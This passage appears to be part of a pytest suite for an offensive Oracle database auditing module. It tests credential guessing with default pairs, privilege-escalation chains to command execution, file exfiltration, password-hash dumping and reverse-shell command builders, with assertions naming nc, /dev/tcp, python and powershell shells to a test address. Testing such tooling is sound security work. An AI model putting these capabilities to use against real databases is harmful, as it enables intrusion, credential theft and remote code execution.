        timeout=1.0,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        username=None,
        password=None,
        as_sysdba=False,
    ):
        if username == "locked":
            raise oracle.OracleAccountLockedError("account locked")
        if username == "expired":
            raise oracle.OracleAccountExpiredError("account expired")
        raise oracle.OracleAuthError("invalid credentials")

    class FakeSocket:
        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    monkeypatch.setattr(oracle.socket, "create_connection", lambda *_args, **_kwargs: FakeSocket())
    monkeypatch.setattr(oracle, "tns_service_fingerprint", lambda *_args, **_kwargs: True)
    base_kwargs = dict(
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        as_sysdba=False,
        show_pdbs=False,
        show_users=False,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=False,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
    )
    locked = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        credential_candidates=[{"username": "locked", "password": "x"}],
        **base_kwargs,
    )
    assert locked["status"] == "account_locked"
    expired = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        credential_candidates=[{"username": "expired", "password": "x"}],
        **base_kwargs,
    )
    assert expired["status"] == "account_expired"


def test_oracle_closed_connection_with_credentials_is_not_service_or_auth_evidence(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(
        oracle.socket,
        "create_connection",
        lambda *_args, **_kwargs: (_ for _ in ()).throw(OSError("connection reset")),
    )
    monkeypatch.setattr(
        oracle,
        "_probe_listener_targets",
        lambda *_args, **_kwargs: [
            {
                "protocol": "tcp",
                "service": "FREEPDB1",
                "sid": None,
                "status": "fail",
                "exists": None,
                "auth_required": None,
                "error": "database or network closed the connection",
            }
        ],
    )
    monkeypatch.setattr(
        oracle,
        "_try_credentials",
        lambda *_args, **_kwargs: (
            None,
            [
                {
                    "username": "scott",
                    "password": "tiger",
                    "ok": False,
                    "error": "database or network closed the connection",
                }
            ],
            None,
        ),
    )
    record = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[{"username": "scott", "password": "tiger"}],
        as_sysdba=False,
        show_pdbs=False,
        show_users=False,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=False,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
    )
    assert record["is_oracle"] is False
    assert record["status"] == "fail"
    assert record["auth_required"] is None


def test_oracle_default_ports_include_conventional_tcps_listener() -> None:
    assert oracle._DEFAULT_PORTS == (1521, 2484, 11521)


def test_oracle_formatters_render_json_and_text() -> None:
    record = {
        "timestamp": "now",
        "host": "127.0.0.1",
        "port": 1521,
        "is_oracle": True,
        "auth_required": True,
        "transport_mode": "tcp",
        "connect_service": "FREEPDB1",
        "status": "valid_credentials",
        "effective_username": "redposture",
        "provided_password": "OracleLab!2026",
        "server_version": "23ai",
        "con_name": "FREEPDB1",
        "listener_targets": [
            {
                "protocol": "tcp",
                "service": "FREEPDB1",
                "sid": None,
                "status": "available",
                "exists": True,
                "error": "invalid credentials",
            }
        ],
        "listener_dump": {
            "status_ok": True,
            "services_ok": True,
            "services": ["FREEPDB1"],
            "sids": ["FREE"],
            "summary": {"password_protected": False, "restricted": False},
        },
        "nne_check": {
            "status": "weak",
            "weak": True,
            "tcp_available": True,
            "tcps_available": False,
            "reasons": ["plaintext TCP listener is available"],
        },
        "pdbs": [{"name": "FREEPDB1", "open_mode": "READ WRITE", "restricted": "NO"}],
        "show_pdbs_limit": None,
        "users": [{"username": "SYSTEM", "account_status": "OPEN"}],
        "show_users_limit": None,
        "schemas": [{"schema_name": "REDPOSTURE"}],
        "show_schemas_limit": None,
        "tables": [{"owner": "REDPOSTURE", "table_name": "ACCOUNTS", "num_rows": 3}],
        "show_tables_limit": None,
        "rows": [{"schema": "REDPOSTURE", "table": "ACCOUNTS", "row": {"ID": 1}}],
        "query_rows": [{"VALUE": 1}],
        "privesc_findings": [{"severity": "HIGH", "title": "CREATE JOB", "result": True, "error": None}],
        "privesc_chain_executed": [
            {"path": "scheduler_rce", "result": True, "method": "scheduler", "status": "executed"}
        ],
        "exec_result": {"ok": True},
        "file_results": [{"ok": False}],
        "wallet_findings": [{"column_name": "WALLET_PASSWORD"}],
        "hashes": [{"name": "SYSTEM"}],
        "sensitive_findings": [{"column_name": "PASSWORD"}],
        "db_links": [{"db_link": "PROD_LINK"}],
    }
    assert "Oracle Database" in oracle._format_detect_record(record, "txt")
    assert "redposture:OracleLab!2026" in oracle._format_record(record, "txt")
    details = oracle._format_detail_records(record, "txt")
    assert any("Listener Targets" in line for line in details)
    assert any("Listener Dump" in line for line in details)
    assert any("NNE Check" in line for line in details)
    assert any("PrivEsc Chain Execution" in line for line in details)
    assert any("PDBs" in line for line in details)
    assert any("Password Hashes" in line for line in details)
    assert '"type": "detect"' in oracle._format_detect_record(record, "json")
    assert oracle._format_detail_records(record, "json")


def test_oracle_credential_attempt_renderer_outputs_full_sweep_without_winner_duplicate() -> None:
    record = {
        "host": "127.0.0.1",
        "port": 1521,
        "status": "weak_default_creds",
        "effective_username": "system",
        "provided_password": "oracle",
        "server_version": "23ai",
        "credential_attempts": [
            {"username": "bad", "password": "bad", "ok": False},
            {"username": "system", "password": "oracle", "ok": True},
            {"username": "dev", "password": "dev", "ok": False},
        ],
    }

    assert oracle._format_record(record, "txt") == ""
    lines = oracle._format_credential_attempts_records(record, "txt")
    assert len(lines) == 3
    assert "[-] bad:bad" in lines[0]
    assert "[+] system:oracle" in lines[1]
    assert "[-] dev:dev" in lines[2]


def test_oracle_transport_and_service_errors_do_not_reject_credentials(monkeypatch: pytest.MonkeyPatch) -> None:
    errors = {
        "bad": oracle.OracleAuthError("invalid credentials"),
        "unknown": oracle.OracleServiceError("listener does not know service"),
        "slow": oracle.OracleClientError("connection timeout"),
    }

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        raise errors[str(kwargs["username"])]

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    winner, attempts, _terminal = oracle._try_credentials(
        "127.0.0.1",
        1521,
        1.0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        as_sysdba=False,
        credential_candidates=[
            {"username": "bad", "password": "bad"},
            {"username": "unknown", "password": "unknown"},
            {"username": "slow", "password": "slow"},
        ],
    )
    assert winner is None
    assert [item["credential_state"] for item in attempts] == ["invalid", "unverified", "unverified"]
    record = {"host": "127.0.0.1", "port": 1521, "credential_attempts": attempts}
    lines = oracle._format_credential_attempts_records(record, "txt")
    assert len(lines) == 2
    assert "[-] bad:bad" in lines[0]
    assert "2 credential check(s) inconclusive" in lines[1]
    assert "unknown:unknown" not in "\n".join(lines)
    assert "slow:slow" not in "\n".join(lines)


def test_oracle_single_explicit_rejection_prints_tested_pair() -> None:
    record = {
        "host": "127.0.0.1",
        "port": 1521,
        "status": "invalid_credentials",
        "credential_attempts": [
            {"username": "system", "password": "wrong", "ok": False, "credential_state": "invalid"}
        ],
    }
    assert oracle._format_record(record, "txt") == ""
    assert oracle._format_credential_attempts_records(record, "txt") == [
        f"{oracle._nxc_prefix(record)} [-] system:wrong"
    ]


def test_oracle_sidecar_artifacts_are_written(tmp_path: Path) -> None:
    output = tmp_path / "oracle.txt"
    record = {
        "timestamp": "now",
        "host": "127.0.0.1",
        "port": 1521,
        "connect_service": "FREEPDB1",
        "effective_username": "redposture",
        "hashes": [{"name": "SYSTEM", "spare4": "S:HASH"}],
        "wallet_findings": [{"path": "cwallet.sso", "ok": True}],
        "file_results": [{"action": "download", "path": "/etc/hostname", "ok": True}],
        "query_rows": [{"VALUE": 1}],
        "db_links": [{"db_link": "PROD_LINK"}],
    }
    oracle._write_oracle_sidecars(record, str(output))
    assert (tmp_path / "oracle.oracle.hashes.john").read_text(encoding="utf-8") == "SYSTEM:S:HASH\n"
    assert '"type": "wallet"' in (tmp_path / "oracle.oracle.wallets.jsonl").read_text(encoding="utf-8")
    assert '"type": "file"' in (tmp_path / "oracle.oracle.files.jsonl").read_text(encoding="utf-8")
    assert '"type": "query_rows"' in (tmp_path / "oracle.oracle.exfil.jsonl").read_text(encoding="utf-8")


def test_oracle_collect_data_listener_nne_file_and_exfil_branches(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    class RichFakeClient(_FakeOracleClient):
        def __init__(self) -> None:
            super().__init__(username="system", password="oracle")
            self.download_offsets: list[int] = []

        def _read_directory_file_chunk(self, path, *, offset=0, amount=30000):
            self.download_offsets.append(offset)
            return {"method": "bfilename", "ok": True, "data": "chunk-data", "error": None}

    local_file = tmp_path / "upload.txt"
    local_file.write_text("payload", encoding="utf-8")
    download_file = tmp_path / "download.txt"
    monkeypatch.setattr(
        oracle,
        "_probe_listener_dump",
        lambda *_args, **_kwargs: {
            "status_ok": True,
            "services_ok": True,
            "summary": {"password_protected": False, "restricted": False},
            "services": ["FREEPDB1"],
            "sids": ["FREE"],
        },
    )
    monkeypatch.setattr(
        oracle,
        "tns_listener_command",
        lambda *_args, protocol="tcp", **_kwargs: {"ok": protocol == "tcp"},
    )

    client = RichFakeClient()
    data = oracle._collect_oracle_data(
        client,
        host="127.0.0.1",
        port=1521,
        protocol="tcp",
        insecure=True,
        listener_dump=True,
        nne_check=True,
        show_pdbs=True,
        show_users=True,
        show_roles=True,
        show_privs=True,
        show_schemas=True,
        show_tables=True,
        schema=None,
        table=None,
        dump_rows=True,
        dump_limit=1,
        query="select 1 from dual",
        privesc_check=True,
        privesc_chain=True,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell="127.0.0.1:4444",
        reverse_shell_type="nc",
        fs_mode="auto",
        os_read="/etc/hostname",
        os_write=f"{local_file}:/tmp/upload.txt",
        download=f"/tmp/remote.txt:{download_file}",
        delete="/tmp/delete.txt",
        wallet_search=True,
        hashes=True,
        sensitive_scan=True,
        dblink_check=True,
    )

    assert data["listener_dump"]["services"] == ["FREEPDB1"]
    assert data["nne_check"]["tcp_available"] is True
    assert data["rows"][0]["table"] == "ACCOUNTS"
    assert data["query_rows"] == [{"VALUE": 1}]
    assert data["exec_result"]["method"] == "scheduler"
    assert {item["action"] for item in data["file_results"]} == {"read", "write", "download", "delete"}
    assert download_file.read_text(encoding="utf-8") == "chunk-data"
    assert data["wallet_findings"]
    assert data["hashes"]
    assert data["sensitive_findings"]
    assert data["db_links"]


def test_oracle_exec_reverse_shell_privesc_and_download_helpers(tmp_path: Path) -> None:
    assert oracle._reverse_shell_command("", "bash") == ""
    assert "nc 10.0.0.1 4444" in oracle._reverse_shell_command("10.0.0.1:4444", "nc")
    assert "python3 -c" in oracle._reverse_shell_command("10.0.0.1:4444", "python")
    assert "powershell" in oracle._reverse_shell_command("10.0.0.1:4444", "powershell")
    assert "/dev/tcp/10.0.0.1/4444" in oracle._reverse_shell_command("10.0.0.1:4444", "bash")
    with pytest.raises(ValueError, match="expected local:remote"):
        oracle._split_path_pair("badpair")

    findings = [
        {"severity": "CRITICAL", "title": "DBA/SYSDBA capability", "result": True},
        {"severity": "HIGH", "title": "CREATE JOB / DBMS_SCHEDULER path", "result": True},
        {"severity": "HIGH", "title": "Java execution privileges", "result": True},
        {"severity": "HIGH", "title": "Directory read/write or external table path", "result": True},
        {"severity": "HIGH", "title": "SELECT ANY DICTIONARY / catalog access", "result": True},
        {"severity": "LOW", "title": "ignored", "result": True},
    ]
    chain = oracle._build_privesc_chain(findings)
    assert {item["path"] for item in chain} >= {
        "direct_dba",
        "scheduler_rce",
        "java_rce",
        "directory_file_ops",
        "dictionary_hashes",
    }
    executed = oracle._execute_privesc_chain(_FakeOracleClient(username="system", password="oracle"), chain)
    assert any(item["path"] == "scheduler_rce" and item["ok"] is True for item in executed)
    assert any(item["path"] == "controlled_dba_grant" and item["ok"] is False for item in executed)

    class ExecFallbackClient(_FakeOracleClient):
        def scheduler_exec(self, command, *, capture_output=False):
            return {"ok": False, "error": "scheduler denied", "output_available": False}

        def java_exec(self, command):
            return {"ok": True, "output": "java-ok", "output_available": True}

    result = oracle._run_oracle_exec(ExecFallbackClient(), "id", "auto")
    assert result["method"] == "java"
    assert result["fallback_errors"][0]["method"] == "scheduler"
    unknown = oracle._run_oracle_exec(ExecFallbackClient(), "id", "unknown")
    assert unknown["ok"] is False
    assert "unknown exec method" in unknown["error"]

    class DownloadClient(_FakeOracleClient):
        def __init__(self, chunks):
            super().__init__()
            self.chunks = list(chunks)

        def _read_directory_file_chunk(self, path, *, offset=0, amount=30000):
            return self.chunks.pop(0)

    failed = oracle._download_oracle_file(
        DownloadClient([{"ok": False, "method": "bfilename", "error": "read denied"}]),
        "/remote",
        str(tmp_path / "new.txt"),
        fs_mode="directory",
    )
    assert failed["ok"] is False
    assert failed["bytes"] == 0

    resume_target = tmp_path / "resume.txt"
    resume_target.write_text("old", encoding="utf-8")
    resumed = oracle._download_oracle_file(
        DownloadClient([{"ok": True, "data": "new", "method": "bfilename"}]),
        "/remote",
        str(resume_target),
        fs_mode="directory",
    )
    assert resumed["ok"] is True
    assert resumed["resumed"] is True
    assert resume_target.read_text(encoding="utf-8") == "oldnew"
